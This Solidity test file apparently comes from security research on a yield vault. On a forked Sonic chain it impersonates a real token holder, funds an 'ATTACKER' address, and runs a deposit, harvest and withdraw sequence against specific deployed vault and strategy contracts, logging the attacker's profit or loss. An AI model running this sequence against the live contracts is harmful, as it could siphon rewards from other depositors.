// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function prank(address) external; }
interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); function totalSupply() external view returns (uint256); }
interface IVault is IERC20 { function deposit(uint256) external; function withdraw(uint256) external; function balance() external view returns (uint256); function getPricePerFullShare() external view returns (uint256); function strategy() external view returns (address); }
interface IStrat { function harvest() external; function balanceOf() external view returns (uint256); function lastHarvestTime() external view returns (uint256); function harvestInterval() external view returns (uint256); function paused() external view returns (bool); }
contract Fresh {
  Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
  address constant VAULT = 0x95857D206f12384913B90dD88257A35901F3651D;
  address constant STRAT = 0xA5dFe9fB3E56845c31cd9C086a604aD86cb57e52;
  address constant HOGLP = 0x784DD93F3c42DCbF88D45E6ad6D3CC20dA169a60;
  address constant GHOG = 0x0e899dA2aD0817ed850ce68f7f489688E4D42D9D;
  address constant OS = 0xb1e25689D55734FD3ffFc939c4C3Eb52DFf8A794;
  address constant HOG = 0xB3804bF38bD170ef65b4De8536d19a8e3600C0A9;
  address constant HOLDER = 0x2A3be5B2447B36bb8C268F5DACE810a535EB1E77;
  address constant ATTACKER = 0x00000000000000000000000000000000000A11cE;
  event log_named_uint(string key, uint256 val);
  function test_fresh() public {
    vm.createSelectFork("https://sonic-rpc.publicnode.com", 84793680);
    emit log_named_uint("ts", block.timestamp);
    emit log_named_uint("vault supply before", IERC20(VAULT).totalSupply());
    emit log_named_uint("vault balance before", IVault(VAULT).balance());
    emit log_named_uint("pps before", IVault(VAULT).getPricePerFullShare());
    emit log_named_uint("strat GHOG before", IERC20(GHOG).balanceOf(STRAT));
    emit log_named_uint("strat OS before", IERC20(OS).balanceOf(STRAT));
    emit log_named_uint("strat HOG before", IERC20(HOG).balanceOf(STRAT));
    emit log_named_uint("strat LP bal before", IStrat(STRAT).balanceOf());
    emit log_named_uint("lastHarvest", IStrat(STRAT).lastHarvestTime());
    emit log_named_uint("interval", IStrat(STRAT).harvestInterval());
    emit log_named_uint("paused", IStrat(STRAT).paused()?1:0);
    uint256 amount = IERC20(HOGLP).balanceOf(HOLDER);
    emit log_named_uint("holder LP", amount);
    vm.prank(HOLDER); IERC20(HOGLP).transfer(ATTACKER, amount);
    vm.prank(ATTACKER); IERC20(HOGLP).approve(VAULT, type(uint256).max);
    vm.prank(ATTACKER); IVault(VAULT).deposit(amount);
    uint256 shares = IERC20(VAULT).balanceOf(ATTACKER);
    emit log_named_uint("shares", shares);
    uint256 b1 = IStrat(STRAT).balanceOf();
    vm.prank(ATTACKER); IStrat(STRAT).harvest();
    uint256 b2 = IStrat(STRAT).balanceOf();
    emit log_named_uint("strat LP after deposit", b1);
    emit log_named_uint("strat LP after harvest", b2);
    emit log_named_uint("lp gain", b2-b1);
    emit log_named_uint("attacker OS callfee", IERC20(OS).balanceOf(ATTACKER));
    emit log_named_uint("vault balance after harvest", IVault(VAULT).balance());
    emit log_named_uint("pps after", IVault(VAULT).getPricePerFullShare());
    emit log_named_uint("strat GHOG after", IERC20(GHOG).balanceOf(STRAT));
    emit log_named_uint("strat OS after", IERC20(OS).balanceOf(STRAT));
    emit log_named_uint("strategy total bal", IStrat(STRAT).balanceOf());
    vm.prank(ATTACKER); IVault(VAULT).withdraw(shares);
    uint256 outb = IERC20(HOGLP).balanceOf(ATTACKER);
    emit log_named_uint("attacker LP out", outb);
    emit log_named_uint("attacker LP profit", outb>amount?outb-amount:0);
    emit log_named_uint("attacker LP loss", outb<amount?amount-outb:0);
  }
}
